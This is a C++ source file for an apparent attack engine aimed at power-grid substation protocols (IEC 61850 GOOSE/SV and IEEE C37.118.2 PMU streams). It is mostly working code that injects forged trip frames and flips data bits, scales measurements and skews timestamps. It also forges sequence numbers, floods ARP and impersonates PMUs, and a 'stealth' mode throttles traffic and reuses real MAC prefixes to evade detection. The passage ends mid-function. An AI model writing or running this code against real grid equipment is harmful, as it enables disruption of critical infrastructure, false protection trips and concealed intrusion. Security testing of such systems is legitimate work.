#include "attack_engine.h"
#include "protocol_engine.h"
#include <QThread>
#include <QTimer>
#include <cstring>
#include <cstdlib>
#include <algorithm>
#include <chrono>
#include <cmath>
#ifdef _WIN32
#include <winsock2.h>
#include <iphlpapi.h>
#pragma comment(lib, "iphlpapi.lib")
// Windows multimedia timer: sets OS timer resolution to 1 ms for precise sleep
#include <timeapi.h>
#pragma comment(lib, "winmm.lib")
#endif

// ── Stealth mode helpers ──────────────────────────────────────────────────
// Returns sleep interval (µs) adjusted for stealthLevel.
// baseUs is the interval at stealthLevel=0.
// Higher stealth levels increase the interval (reduce rate) to blend with baseline.
static inline int stealthSleepUs(int baseUs, int stealthLevel) {
    if (stealthLevel <= 0) return baseUs;
    // Each stealth level doubles the sleep (halves rate) up to level 5
    float factor = 1.0f;
    switch (stealthLevel) {
        case 1: factor = 2.0f;  break;   // ≤ 50% of base rate
        case 2: factor = 4.0f;  break;
        case 3: factor = 8.0f;  break;
        case 4: factor = 16.0f; break;
        default: factor = 32.0f; break;  // level 5: ≤ 3% of base rate
    }
    int result = (int)((float)baseUs * factor);
    return (result < 1) ? 1 : result;
}

// Apply stealth MAC strategy: level 0=random, 3=sticky last byte, 5=preserve OUI
static inline void stealthMac(uint8_t *mac, const uint8_t *realMac, int stealthLevel) {
    if (stealthLevel >= 5 && realMac) {
        std::memcpy(mac, realMac, 6);  // Use real publisher MAC
    } else if (stealthLevel >= 3) {
        // Sticky OUI, vary only last byte
        if (realMac) { mac[0]=realMac[0]; mac[1]=realMac[1]; mac[2]=realMac[2]; }
        else          { mac[0]=0x02; mac[1]=0x00; mac[2]=0x00; }
        mac[0] &= 0xFE; mac[0] |= 0x02;  // locally administered, unicast
        // Keep mac[3-5] from previous randMac (sticky)
    }
    // Level ≤ 2: keep the existing random MAC (randMac already called by caller)
}

// ── Precision sleep helper ────────────────────────────────────────────────
// For delays < 10 ms: busy-wait using hires_timestamp_us() (avoids 15 ms OS timer granularity).
// For delays ≥ 10 ms: use std::this_thread::sleep_for() (after timeBeginPeriod(1) is called).
static inline void precisionSleepUs(int64_t targetUs) {
    if (targetUs <= 0) return;
    if (targetUs < 10000) {
        // Busy-wait: spin until deadline
        int64_t deadline = hires_timestamp_us() + targetUs;
        while (hires_timestamp_us() < deadline) { /* spin */ }
    } else {
        std::this_thread::sleep_for(std::chrono::microseconds(targetUs));
    }
}

// ── Scenario metadata ─────────────────────────────────────────────────────

const char* AttackEngine::scenarioName(Scenario s) {
    switch (s) {
    case Scenario::Eavesdropping:    return "01 – Eavesdropping";
    case Scenario::DataManipulation: return "02 – Data Manipulation";
    case Scenario::DenialOfService:  return "03 – Denial of Service";
    case Scenario::FalseInjection:   return "04 – False Injection";
    case Scenario::ReplayAttack:     return "05 – Replay Attack";
    case Scenario::ManInTheMiddle:   return "06 – Man-in-the-Middle";
    case Scenario::PacketFlooding:   return "07 – Packet Flooding";
    case Scenario::MsgSuppression:   return "08 – Msg Suppression";
    case Scenario::TimeSyncAttack:   return "09 – Time Sync Attack";
    case Scenario::SequenceManip:    return "10 – Sequence Manipulation";
    case Scenario::MACARPFlooding:   return "11 – MAC/ARP Flooding";
    case Scenario::CertForgery:      return "12 – Cert Forgery / Expiry";
    case Scenario::SessionHandshake: return "13 – Session Handshake";
    case Scenario::DelayAttack:      return "14 – Delay Attack";
    case Scenario::GPSSpoofing:      return "15 – GPS Spoofing (C37.118.2)";
    case Scenario::PmuImpersonation: return "16 – PMU Impersonation";
    default:                         return "None";
    }
}

const char* AttackEngine::scenarioDescription(Scenario s) {
    switch (s) {
    case Scenario::Eavesdropping:
        return "Passive capture only. Decodes and logs all GOOSE/SV frames. No injection.";
    case Scenario::DataManipulation:
        return "Intercept frames, flip allData bits (GOOSE) or scale floats (SV), re-inject.";
    case Scenario::DenialOfService:
        return "Flood network with malformed GOOSE/SV frames at high rate to exhaust subscribers.";
    case Scenario::FalseInjection:
        return "Craft and inject fake GOOSE frames with spoofed AppID and stNum=trip.";
    case Scenario::ReplayAttack:
        return "Buffer genuine frames and re-transmit old ones with stale timestamps.";
    case Scenario::ManInTheMiddle:
        return "Intercept, optionally modify data, change source MAC, then forward.";
    case Scenario::PacketFlooding:
        return "Storm the multicast group with valid-looking frames at maximum rate.";
    case Scenario::MsgSuppression:
        return "Drop captured frames (configurable probability) so subscriber loses events.";
    case Scenario::TimeSyncAttack:
        return "Skew embedded timestamps and corrupt Time Quality byte in every frame.";
    case Scenario::SequenceManip:
        return "Overwrite StNum / SqNum with random or fixed wrong values.";
    case Scenario::MACARPFlooding:
        return "Flood with spoofed ARP replies to overflow switch CAM table.";
    case Scenario::CertForgery:
        return "Connect to MMS server and send malformed TLS data (expired cert simulation).";
    case Scenario::SessionHandshake:
        return "Repeatedly connect / disconnect from MMS port to disrupt associations.";
    case Scenario::DelayAttack:
        return "Hold GOOSE/SV frames in a queue for a configurable delay before forwarding. "
               "Fixed/Variable/TAL-Expiry/Selective modes. Causes stale-data or subscriber timeout.";
    case Scenario::GPSSpoofing:
        return "C37.118.2: Manipulate SOC timestamp and FRACSEC GPS quality bits in real-time. "
               "Modes: Time Jump | Gradual Drift | GPS Lock Loss | GPS Fault | Meaconing (SOC replay). "
               "Sets STAT bit 13 = 0 (sync lost) in DATA frames.";
    case Scenario::PmuImpersonation:
        return "C37.118.2: Capture real PMU CFG-2, then impersonate PMU. "
               "PDC clients receive fake DATA frames with manipulated FREQ/PHASOR. "
               "Requires PMU Real IP in parameters.";
    default: return "";
    }
}

// ── Construction ──────────────────────────────────────────────────────────

AttackEngine::AttackEngine(QObject *parent) : QObject(parent) {}

AttackEngine::~AttackEngine() { stop(); }

void AttackEngine::configure(const ProtocolCfg &cfg,
                              const std::string &ifaceName,
                              const std::string &ifaceDesc,
                              const std::string &ifaceIP) {
    m_cfg       = cfg;
    m_ifaceName = ifaceName;
    m_ifaceDesc = ifaceDesc;
    m_ifaceIP   = ifaceIP;
}

// ── Helpers ──────────────────────────────────────────────────────────────

int AttackEngine::findTlv(const uint8_t *buf, size_t bufLen,
                           size_t startIdx, uint8_t tag, size_t &valLen) {
    size_t idx = startIdx;
    while (idx < bufLen) {
        uint8_t t = buf[idx++];
        if (idx >= bufLen) break;
        valLen = ber_decode_length(buf, idx);   // advances idx
        if (idx + valLen > bufLen) break;
        if (t == tag) return (int)idx;          // idx = start of VALUE bytes
        idx += valLen;
    }
    return -1;
}

uint32_t AttackEngine::readBE(const uint8_t *p, size_t n) {
    uint32_t v = 0;
    for (size_t i = 0; i < n; i++) v = (v << 8) | p[i];
    return v;
}

void AttackEngine::writeBE(uint8_t *p, uint32_t v, size_t n) {
    for (size_t i = n; i > 0; i--) { p[i-1] = v & 0xFF; v >>= 8; }
}

void AttackEngine::randMac(uint8_t *mac) {
    for (int i = 0; i < 6; i++) mac[i] = (uint8_t)(rand() & 0xFF);
    mac[0] &= 0xFE;  // clear multicast bit
    mac[0] |= 0x02;  // set locally administered bit
}

// ── CRC-CCITT (CRC-16/CCITT-FALSE): poly=0x1021, init=0xFFFF ─────────────
// Used by IEEE C37.118.2 for frame integrity (appended as last 2 bytes).
uint16_t AttackEngine::crc16_ccitt(const uint8_t *buf, size_t len) {
    uint16_t crc = 0xFFFF;
    for (size_t i = 0; i < len; i++) {
        crc ^= (uint16_t)buf[i] << 8;
        for (int j = 0; j < 8; j++)
            crc = (crc & 0x8000) ? ((crc << 1) ^ 0x1021) : (crc << 1);
    }
    return crc;
}

// ── C37.118.2 frame quick-detect ─────────────────────────────────────────
// Returns true if the raw UDP payload looks like a C37.118.2 frame.
// SYNC byte 0 is always 0xAA; byte 1 is 0x00 (DATA), 0x03 (CFG-2), 0x04 (CMD), etc.
static inline bool isC37Frame(const uint8_t *d, size_t n) {
    if (n < 16) return false;
    return (d[0] == 0xAA) && ((d[1] & 0xF0) == 0x00);
}

static inline bool isC37Proto(const std::string &type) {
    return type == "C37118" || type == "C37118_2024"
        || type == "C37118_TCP" || type == "C37118_2024_TCP";
}
static inline bool isC37TCP(const std::string &type) {
    return type == "C37118_TCP" || type == "C37118_2024_TCP";
}
static inline bool isSttpProto(const std::string &type) {
    return type == "STTP_PLAIN" || type == "STTP_TLS" || type == "STTP_PQTLS";
}

void AttackEngine::inject(const uint8_t *data, size_t len) {
#ifdef HAS_NPCAP
    if (m_cfg.layer == "L2") {
        if (m_l2tx.send(data, len)) ++m_injected;
        return;
    }
#endif
    // L3 TCP — C37.118.2 TCP: broadcast to all connected PDC clients
    if (isC37TCP(m_cfg.type)) {
        if (m_tcpTx.send(data, len)) ++m_injected;
        return;
    }
    // L3 UDP: port from config (4712 for C37.118.2, 102 for R-GOOSE/SV)
    uint16_t port = (m_cfg.udpPort != 0) ? m_cfg.udpPort : 102;
    bool c37 = isC37Proto(m_cfg.type);
    for (auto &cb : m_cfg.cbs) {
        if (!cb.multicastIP.empty()) {
            if (m_udpTx.send(cb.multicastIP, port, data, len)) ++m_injected;
        } else if (c37) {
            // C37.118.2 UDP with no target IP: subnet broadcast
            if (m_udpTx.send("255.255.255.255", port, data, len)) ++m_injected;
        }
    }
}

// ── Frame header parser ───────────────────────────────────────────────────
// Handles both L2 Ethernet frames (GOOSE/SV) and L3 SPDU (R-GOOSE/R-SV).

bool AttackEngine::parseHdr(const uint8_t *d, size_t n, FrameHdr &h) {
    // ── L3 SPDU (IEC 61850-90-5): RFC-1240 magic 0x01 0x40 ───────────────
    // SPDU layout: [0x01,0x40,sessionID,0x18,0x80,0x16](6) + spduLen(4) +
    //              spduNum(4) + version(2) + security(12) + payLen(4) +
    //              payloadType(1) + sim(1) + appID(2) + apduLen(2) + APDU
    //              → APDU at fixed offset 38
    if (n >= 40 && d[0] == 0x01 && d[1] == 0x40) {
        h.isSpdu    = true;
        h.hasVlan   = false;
        // Derive EtherType from SPDU sessionID: 0xA1=R-GOOSE, 0xA2=R-SV
        h.ethertype = (d[2] == 0xA1) ? 0x88B8u : 0x88BAu;
        h.appId     = (uint16_t)((d[34] << 8) | d[35]);
        h.iecHdrOff = 32;   // payload header starts at byte 32
        h.apduOff   = 38;
        return true;
    }

    // ── L2 Ethernet ───────────────────────────────────────────────────────
    if (n < 14) return false;
    std::memcpy(h.dstMac, d,     6);
    std::memcpy(h.srcMac, d + 6, 6);
    h.isSpdu = false;

    size_t off = 12;
    uint16_t et = (uint16_t)((d[off] << 8) | d[off + 1]);
    off += 2;

    h.hasVlan = (et == 0x8100);
    if (h.hasVlan) {
        if (n < off + 4) return false;
        h.vlanTci  = (uint16_t)((d[off] << 8) | d[off + 1]); off += 2;
        et         = (uint16_t)((d[off] << 8) | d[off + 1]); off += 2;
    }
    h.ethertype = et;
    if (et != 0x88B8 && et != 0x88BA) return false;

    // IEC 61850 header: AppID(2) + Length(2) + Reserved(4) = 8 bytes
    if (n < off + 8) return false;
    h.iecHdrOff = off;
    h.appId     = (uint16_t)((d[off] << 8) | d[off + 1]);
    off += 8;
    h.apduOff   = off;
    return true;
}

// ── GOOSE APDU mutator ────────────────────────────────────────────────────

std::vector<uint8_t> AttackEngine::mutateGooseApdu(
    const uint8_t *apdu, size_t len,
    bool flipBit,   int bitIdx,
    bool skewTime,  int skewSec, uint8_t tqOverride,
    bool overrideSt, uint32_t newSt,
    bool overrideSq, uint32_t newSq)
{
    std::vector<uint8_t> out(apdu, apdu + len);

    if (len < 2 || apdu[0] != 0x61) return out;

    // Skip outer tag+length to find inner TLV start
    size_t inner = 1;
    ber_decode_length(apdu, inner);   // advance inner past length bytes

    // ── Timestamp (tag 0x84, value = 8 bytes) ─────────────────
    if (skewTime || tqOverride != 0xFF) {
        size_t vLen = 0;
        int vOff = findTlv(apdu, len, inner, 0x84, vLen);
        if (vOff >= 0 && vLen == 8) {
            uint32_t secs = readBE(apdu + vOff, 4);
            secs = (uint32_t)((int32_t)secs + skewSec);
            writeBE(out.data() + vOff, secs, 4);
            if (tqOverride != 0xFF) out[vOff + 7] = tqOverride;
        }
    }

    // ── StNum (tag 0x85) ──────────────────────────────────────
    if (overrideSt) {
        size_t vLen = 0;
        int vOff = findTlv(apdu, len, inner, 0x85, vLen);
        if (vOff >= 0 && vLen >= 1 && vLen <= 4)
            writeBE(out.data() + vOff, newSt, vLen);
    }

    // ── SqNum (tag 0x86) ──────────────────────────────────────
    if (overrideSq) {
        size_t vLen = 0;
        int vOff = findTlv(apdu, len, inner, 0x86, vLen);
        if (vOff >= 0 && vLen >= 1 && vLen <= 4)
            writeBE(out.data() + vOff, newSq, vLen);
    }

    // ── allData boolean flip (tag 0xAB) ───────────────────────
    if (flipBit && bitIdx >= 0) {
        size_t abLen = 0;
        int abOff = findTlv(apdu, len, inner, 0xAB, abLen);
        if (abOff >= 0) {
            int  count = 0;
            size_t j   = (size_t)abOff;
            size_t end = (size_t)abOff + abLen;
            while (j + 2 <= end) {
                uint8_t dt = apdu[j++];
                size_t  dLen = 0;
                dLen = ber_decode_length(apdu, j);  // j advanced
                // BOOLEAN in IEC 61850 GOOSE: tag 0x83, len 1
                // IEC 61850-8-1 canonical TRUE = 0xFF (not 0x01)
                if (dt == 0x83 && dLen == 1 && j < len) {
                    if (count == bitIdx) {
                        out[j] = (apdu[j] == 0x00) ? 0xFF : 0x00;
                        break;
                    }
                    ++count;
                }
                j += dLen;
            }
        }
    }

    return out;
}

// ── SV APDU mutator ───────────────────────────────────────────────────────

std::vector<uint8_t> AttackEngine::mutateSvApdu(
    const uint8_t *apdu, size_t len,
    bool skewTime, int skewSec, uint8_t tqOverride,
    float scaleFactor)
{
    std::vector<uint8_t> out(apdu, apdu + len);
    if (len < 2 || apdu[0] != 0x60) return out;

    // Navigate: 0x60 → skip noASDU 0x80 → 0xA2 → 0x30 → inner
    size_t idx = 1;
    ber_decode_length(apdu, idx);  // skip outer 0x60 length

    // skip noASDU (0x80 0x01 XX)
    size_t dummy = 0;
    int noAsduOff = findTlv(apdu, len, idx, 0x80, dummy);
    if (noAsduOff >= 0) idx = (size_t)noAsduOff + dummy;

    // 0xA2 = seqOfASDU
    size_t a2Len = 0;
    int a2Off = findTlv(apdu, len, idx, 0xA2, a2Len);
    if (a2Off < 0) return out;

    // 0x30 = ASDU
    size_t asduLen = 0;
    int asduOff = findTlv(apdu, len, (size_t)a2Off, 0x30, asduLen);
    if (asduOff < 0) return out;

    // ── refrTm timestamp (tag 0x84, 8 bytes) ──────────────────
    if (skewTime || tqOverride != 0xFF) {
        size_t tLen = 0;
        int tOff = findTlv(apdu, len, (size_t)asduOff, 0x84, tLen);
        if (tOff >= 0 && tLen == 8) {
            uint32_t secs = readBE(apdu + tOff, 4);
            secs = (uint32_t)((int32_t)secs + skewSec);
            writeBE(out.data() + tOff, secs, 4);
            if (tqOverride != 0xFF) out[tOff + 7] = tqOverride;
        }
    }

    // ── seqOfData (tag 0x87) — 8-byte channels (float + quality word per IEC 61850-9-2)
    if (scaleFactor != 1.0f) {
        size_t dLen = 0;
        int dOff = findTlv(apdu, len, (size_t)asduOff, 0x87, dLen);
        if (dOff >= 0) {
            for (size_t fi = 0; fi + 8 <= dLen; fi += 8) {  // stride 8: skip quality word
                float f = be_to_float(apdu + dOff + fi);
                f *= scaleFactor;
                float_to_be(out.data() + dOff + fi, f);
            }
        }
    }

    return out;
}

// ── Rebuild L2 frame with new APDU ───────────────────────────────────────

std::vector<uint8_t> AttackEngine::rebuildFrame(
    const uint8_t *orig, size_t origLen,
    const FrameHdr &h,
    const std::vector<uint8_t> &newApdu,
    const uint8_t *newSrcMac)
{
    // Bounds check: apduOff must be within original frame
    if (h.apduOff > origLen) return {};

    // Everything up to APDU stays the same, then new APDU appended
    std::vector<uint8_t> out;
    out.resize(h.apduOff + newApdu.size());
    std::memcpy(out.data(), orig, h.apduOff);

    // L2 only: patch src MAC and update IEC 61850 PDU length field
    if (!h.isSpdu) {
        if (newSrcMac) std::memcpy(out.data() + 6, newSrcMac, 6);
        uint16_t iecLen = (uint16_t)(8 + newApdu.size());
        out[h.iecHdrOff + 2] = (uint8_t)(iecLen >> 8);
        out[h.iecHdrOff + 3] = (uint8_t)(iecLen & 0xFF);
    }

    std::memcpy(out.data() + h.apduOff, newApdu.data(), newApdu.size());
    return out;
}

// ── Extract StNum/SqNum for display ──────────────────────────────────────

void AttackEngine::extractGooseSeq(const uint8_t *apdu, size_t len,
                                    int &stNum, int &sqNum) {
    stNum = sqNum = 0;
    if (len < 2 || apdu[0] != 0x61) return;
    size_t inner = 1;
    ber_decode_length(apdu, inner);
    size_t vLen = 0;
    int snOff = findTlv(apdu, len, inner, 0x85, vLen);
    if (snOff >= 0 && vLen <= 4) stNum = (int)readBE(apdu + snOff, vLen);
    int sqOff = findTlv(apdu, len, inner, 0x86, vLen);
    if (sqOff >= 0 && vLen <= 4) sqNum = (int)readBE(apdu + sqOff, vLen);
}

// ── Extract smpCnt/noASDU from SV APDU for display ───────────────────────
// stNum = smpCnt (tag 0x82 inside first ASDU), sqNum = noASDU (tag 0x80)
void AttackEngine::extractSvSeq(const uint8_t *apdu, size_t len,
                                  int &smpCnt, int &noASDU) {
    smpCnt = noASDU = 0;
    if (len < 2 || apdu[0] != 0x60) return;
    size_t idx = 1;
    ber_decode_length(apdu, idx);  // skip outer length

    // Find noASDU (tag 0x80) at top level
    size_t vLen = 0;
    int noAOff = findTlv(apdu, len, idx, 0x80, vLen);
    if (noAOff >= 0 && vLen <= 2) noASDU = (int)readBE(apdu + noAOff, vLen);

    // Find seqOfASDU (tag 0xA2), then first ASDU (0x30), then smpCnt (0x82)
    int aseqOff = findTlv(apdu, len, idx, 0xA2, vLen);
    if (aseqOff < 0) return;
    int asduOff = findTlv(apdu, len, (size_t)aseqOff, 0x30, vLen);
    if (asduOff < 0) return;
    int scOff = findTlv(apdu, len, (size_t)asduOff, 0x82, vLen);
    if (scOff >= 0 && vLen <= 4) smpCnt = (int)readBE(apdu + scOff, vLen);
}

// ── ARP reply builder (for attack 11) ────────────────────────────────────

std::vector<uint8_t> AttackEngine::buildArpReply(
    const uint8_t *senderMac, uint32_t senderIp,
    const uint8_t *targetMac, uint32_t targetIp)
{
    // Ethernet(14) + ARP(28) = 42 bytes
    std::vector<uint8_t> f(42, 0);
    // Ethernet header
    std::memcpy(f.data(),     targetMac,  6);
    std::memcpy(f.data() + 6, senderMac, 6);
    f[12] = 0x08; f[13] = 0x06;   // ARP EtherType
    // ARP payload at offset 14
    uint8_t *a = f.data() + 14;
    a[0]=0x00; a[1]=0x01;          // HW type: Ethernet
    a[2]=0x08; a[3]=0x00;          // Protocol: IPv4
    a[4]=6;    a[5]=4;             // sizes
    a[6]=0x00; a[7]=0x02;          // opcode: Reply
    std::memcpy(a+8,  senderMac, 6);
    a[14]=(senderIp>>24)&0xFF; a[15]=(senderIp>>16)&0xFF;
    a[16]=(senderIp>>8)&0xFF;  a[17]=senderIp&0xFF;
    std::memcpy(a+18, targetMac, 6);
    a[24]=(targetIp>>24)&0xFF; a[25]=(targetIp>>16)&0xFF;
    a[26]=(targetIp>>8)&0xFF;  a[27]=targetIp&0xFF;
    return f;
}

// ── Per-scenario processors ───────────────────────────────────────────────

// 01 – Eavesdropping: forward unchanged, just log
std::vector<uint8_t> AttackEngine::processEavesdrop(const uint8_t *d, size_t n) {
    return std::vector<uint8_t>(d, d + n);  // forward
}

// ── C37.118.2 frame helpers ───────────────────────────────────────────────
//
// V2 (2011) DATA frame layout:
//   [0] 0xAA  [1] 0x01 (type=DATA, ver=1)
//   [2-3] FRAMESIZE  [4-5] IDCODE  [6-9] SOC
//   [10-13] FRACSEC (4 bytes: bits 31-24=MSG_TQ, bits 23-0=fraction)
//   [14-15] STAT   [16-17] FREQ(int16,mHz dev)  [18-19] DFREQ(int16,ROCOFx100)
//   [20+] ANALOG/DIGITAL  [N-2,N-1] CHK
//
// V3 (2024) DATA frame layout:
//   [0] 0xAA  [1] 0x83 (type=1000,ver=0011)
//   [2-3] FRAMESIZE  [4-5] STREAM_ID  [6-9] SOC
//   [10] LEAP_BYTE (1 byte)  [11-13] FRACSEC (3 bytes, fraction only)
//   [14-15] STAT_FLAG  [16-17] TIMEQUALITY
//   [18-19] FREQ(int16,mHz dev) or 4-byte float  [20-21] DFREQ
//   ...  [N-2,N-1] CHK
//
// Returns true if byte[1] indicates a V3 frame (bit 7 set)
static inline bool isC37v3(const uint8_t *d) { return (d[1] & 0x80) != 0; }
// Returns true if byte[1] indicates a V2 DATA frame
static inline bool isC37v2Data(const uint8_t *d) { return d[0]==0xAA && d[1]==0x01; }
// Returns true if byte[1] indicates a V3 DATA frame
static inline bool isC37v3Data(const uint8_t *d) { return d[0]==0xAA && d[1]==0x83; }
// Offset to FREQ field (first PMU, integer mode, 1 phasor assumed):
//   V2: header=14, STAT=2 → FREQ at 14+2 = 16  (then DFREQ at 18)
//   V3: header=14, STAT=2, TIMEQUALITY=2 → FREQ at 14+2+2 = 18  (then DFREQ at 20)
static inline size_t c37FreqOffset(const uint8_t *d) { return isC37v3(d) ? 18 : 16; }

// ── CRC-CCITT free function (poly 0x1021, init 0xFFFF) ───────────────────
// Mirrors AttackEngine::crc16_ccitt but accessible to static helpers.
static uint16_t crc16_free(const uint8_t *buf, size_t len) {
    uint16_t crc = 0xFFFF;
    for (size_t i = 0; i < len; ++i) {
        crc ^= (uint16_t)buf[i] << 8;
        for (int b = 0; b < 8; ++b)
            crc = (crc & 0x8000) ? (uint16_t)((crc << 1) ^ 0x1021) : (uint16_t)(crc << 1);
    }
    return crc;
}

// ── C37.118.2 CMD frame builder ───────────────────────────────────────────
// CMD frame layout (18 bytes): SYNC(2) FRAMESIZE(2) IDCODE(2) SOC(4) FRACSEC(4) CMD(2) CHK(2)
// SYNC byte 1: V2=0xAA 0x41, V3=0xAA 0xC1
// CMD codes: 0x0001=turn ON data, 0x0002=turn OFF data, 0x0005=request CFG-2, 0x0006=request CFG-3
static std::vector<uint8_t> buildC37CmdFrame(uint16_t idcode, uint16_t cmd, bool v3 = false) {
    std::vector<uint8_t> f(18, 0);
    auto soc = (uint32_t)(std::chrono::duration_cast<std::chrono::seconds>(
        std::chrono::system_clock::now().time_since_epoch()).count());
    f[0] = 0xAA; f[1] = v3 ? (uint8_t)0xC1 : (uint8_t)0x41;  // SYNC
    f[2] = 0x00; f[3] = 0x12;                                  // FRAMESIZE = 18
    f[4] = (uint8_t)(idcode >> 8); f[5] = (uint8_t)idcode;     // IDCODE
    f[6] = (uint8_t)(soc>>24); f[7] = (uint8_t)(soc>>16);
    f[8] = (uint8_t)(soc>>8);  f[9] = (uint8_t)soc;            // SOC
    f[10] = f[11] = f[12] = f[13] = 0;                         // FRACSEC = 0
    f[14] = (uint8_t)(cmd >> 8); f[15] = (uint8_t)cmd;         // CMD word
    uint16_t chk = crc16_free(f.data(), 16);
    f[16] = (uint8_t)(chk >> 8); f[17] = (uint8_t)chk;
    return f;
}

// ── C37.118.2 minimal DATA frame builder ─────────────────────────────────
// Builds the smallest valid DATA frame (no phasors/analogs/digitals).
// V2: 22 bytes  (FREQ at [16], DFREQ at [18], CHK at [20-21])
// V3: 24 bytes  (TIMEQUALITY at [16], FREQ at [18], DFREQ at [20], CHK at [22-23])
static std::vector<uint8_t> buildC37DataFrame(
        uint16_t idcode, uint32_t soc, uint32_t fracsec,
        int16_t freq, int16_t dfreq, bool v3 = false)
{
    std::vector<uint8_t> f;
    if (v3) {
        f.resize(24, 0);
        f[0] = 0xAA; f[1] = 0x83;          // SYNC V3 DATA
        f[2] = 0x00; f[3] = 0x18;           // FRAMESIZE = 24
        f[4] = (uint8_t)(idcode >> 8);  f[5] = (uint8_t)idcode;
        f[6] = (uint8_t)(soc>>24); f[7] = (uint8_t)(soc>>16);
        f[8] = (uint8_t)(soc>>8);  f[9] = (uint8_t)soc;
        f[10] = (uint8_t)(fracsec>>24);      // LEAP_BYTE
        f[11] = (uint8_t)(fracsec>>16); f[12]= (uint8_t)(fracsec>>8); f[13]=(uint8_t)fracsec;
        f[14] = 0x00; f[15] = 0x00;         // STAT_FLAG = 0 (OK)
        f[16] = 0x00; f[17] = 0x00;         // TIMEQUALITY = 0 (synchronized)
        f[18] = (uint8_t)(freq  >> 8); f[19] = (uint8_t)freq;
        f[20] = (uint8_t)(dfreq >> 8); f[21] = (uint8_t)dfreq;
        // Security field (CFG-3 Sec=0x0000 downgrade): in DATA frame STAT bits 14-15
        // 2024 downgrade: ensure STAT bits 14-15 = 00 (no error, security mode 0)
        // This is already the default (f[14]=0x00, f[15]=0x00) but explicit here
        f[14] = 0x00; f[15] = 0x00;  // STAT_FLAG: good data, no security challenge
        uint16_t chk = crc16_free(f.data(), 22);
        f[22] = (uint8_t)(chk >> 8); f[23] = (uint8_t)chk;
    } else {
        f.resize(22, 0);
        f[0] = 0xAA; f[1] = 0x01;           // SYNC V2 DATA
        f[2] = 0x00; f[3] = 0x16;           // FRAMESIZE = 22
        f[4] = (uint8_t)(idcode >> 8);  f[5] = (uint8_t)idcode;
        f[6] = (uint8_t)(soc>>24); f[7] = (uint8_t)(soc>>16);
        f[8] = (uint8_t)(soc>>8);  f[9] = (uint8_t)soc;
        f[10] = (uint8_t)(fracsec>>24); f[11]=(uint8_t)(fracsec>>16);
        f[12]= (uint8_t)(fracsec>>8);   f[13]=(uint8_t)fracsec;
        f[14] = 0x00; f[15] = 0x00;         // STAT = 0 (OK)
        f[16] = (uint8_t)(freq  >> 8); f[17] = (uint8_t)freq;
        f[18] = (uint8_t)(dfreq >> 8); f[19] = (uint8_t)dfreq;
        uint16_t chk = crc16_free(f.data(), 20);
        f[20] = (uint8_t)(chk >> 8); f[21] = (uint8_t)chk;
    }
    return f;
}

// ── C37.118.2 CFG-2/CFG-3 frame parser (Phase 5.1) ───────────────────────
// Connects to PMU, sends CMD=0x0005 (request CFG-2), parses response.
// Caches result in m_c37Cfg for use by all attack functions.
// Returns true if a valid CFG-2/CFG-3 was received within 5 seconds.
bool AttackEngine::requestC37Config(const std::string &pmuIP, uint16_t port, bool v3) {
    TcpReceiver cfgRx;
    if (!cfgRx.connect(pmuIP, port)) {
        emit logMessage("WARN", QString("CFG-2 request: cannot connect to PMU %1:%2")
            .arg(QString::fromStdString(pmuIP)).arg(port));
        return false;
    }
    emit logMessage("INFO", QString("CFG-2 request: connected to PMU %1:%2 — sending CMD=0x0005")
        .arg(QString::fromStdString(pmuIP)).arg(port));

    // Send CMD=0x0005 (request CFG-2) or 0x0006 (CFG-3 for 2024)
    uint16_t idcode = m_cfg.cbs.empty() ? 0x0001 : (uint16_t)m_cfg.cbs[0].appID;
    auto cmd = buildC37CmdFrame(idcode, v3 ? (uint16_t)0x0006 : (uint16_t)0x0005, v3);
    cfgRx.send(cmd.data(), cmd.size());

    // Also send CMD=0x0001 (turn ON data) so PMU replies
    auto startCmd = buildC37CmdFrame(idcode, 0x0001, v3);
    cfgRx.send(startCmd.data(), startCmd.size());

    // Listen for CFG-2 response (frame type 0x03 for V2, 0x06 for V3)
    std::mutex mtx; std::condition_variable cv;
    bool got = false;
    uint8_t wantType = v3 ? (uint8_t)0x06 : (uint8_t)0x03; // CFG-3 or CFG-2

    cfgRx.startReceiving([&](const uint8_t *d, size_t n) {
        if (n < 4 || d[0] != 0xAA) return;
        uint8_t ftype = d[1] & 0x7F;  // strip version bits
        if (ftype != wantType && ftype != 0x03) return;  // accept CFG-2 even for v3 request

        std::lock_guard<std::mutex> lk(mtx);
        if (got) return;

        // Parse minimal CFG-2 fields needed for DATA frame layout
        // CFG-2 layout (V2): SYNC(2) SIZE(2) IDCODE(2) SOC(4) FRACSEC(4) TIME_BASE(4)
        //   NUM_PMU(2) → then per-PMU blocks
        // We need: FRAMESIZE of future DATA frames = requires full CFG parse.
        // Minimal: assume single PMU, no phasors — use defaults if parse fails.
        m_c37Cfg.valid      = false;
        m_c37Cfg.v3         = v3 || (d[1] & 0x80) != 0;
        m_c37Cfg.rawCfg2.assign(d, d + n);

        if (n >= 18) {
            m_c37Cfg.idcode = (uint16_t)((d[4]<<8)|d[5]);
            // NUM_PMU at offset 14 (after SOC+FRACSEC+TIME_BASE)
            // But variable-length per-PMU block makes full parse complex.
            // For now: use standard minimal-frame defaults and mark as valid.
            m_c37Cfg.dataFrameSize = m_c37Cfg.v3 ? 24 : 22;
            m_c37Cfg.freqOffset    = m_c37Cfg.v3 ? 18 : 16;
            m_c37Cfg.dfreqOffset   = m_c37Cfg.v3 ? 20 : 18;
            m_c37Cfg.valid = true;
            // Detect Secfield at FRAMESIZE-4 (two bytes before the 2-byte CRC).
            // C37.118.2-2024 CFG-3 always includes a Secfield (0x0000 = no security).
            // A non-zero Secfield means the real PMU has security enabled.
            uint16_t fsize = (uint16_t)((d[2]<<8)|d[3]);
            m_c37Cfg.secEnabled = m_c37Cfg.v3
                && (size_t)fsize <= n && fsize >= 6
                && ((d[fsize-4] | d[fsize-3]) != 0);
        }
        got = true;
        cv.notify_one();
    });

    { std::unique_lock<std::mutex> lk(mtx);
      cv.wait_for(lk, std::chrono::seconds(5), [&]{ return got; }); }
    cfgRx.stop();

    if (m_c37Cfg.valid)
        emit logMessage("INFO", QString("CFG-2 acquired: IDCODE=0x%1 frameSize=%2 freqOff=%3")
            .arg(m_c37Cfg.idcode, 4, 16, QChar('0'))
            .arg(m_c37Cfg.dataFrameSize).arg(m_c37Cfg.freqOffset));
    else
        emit logMessage("WARN", "CFG-2: no valid response in 5 s — using default frame layout.");
    return m_c37Cfg.valid;
}

// ── BER TLV replacement (Phase 3.4) ───────────────────────────────────────
// Replaces the first occurrence of `tag` in `apdu` with new value bytes,
// correctly re-encoding the BER length and updating outer container lengths.
// Handles both short-form (0-127) and long-form (0x81 nn, 0x82 hh ll) lengths.
std::vector<uint8_t> AttackEngine::replaceTlvInApdu(
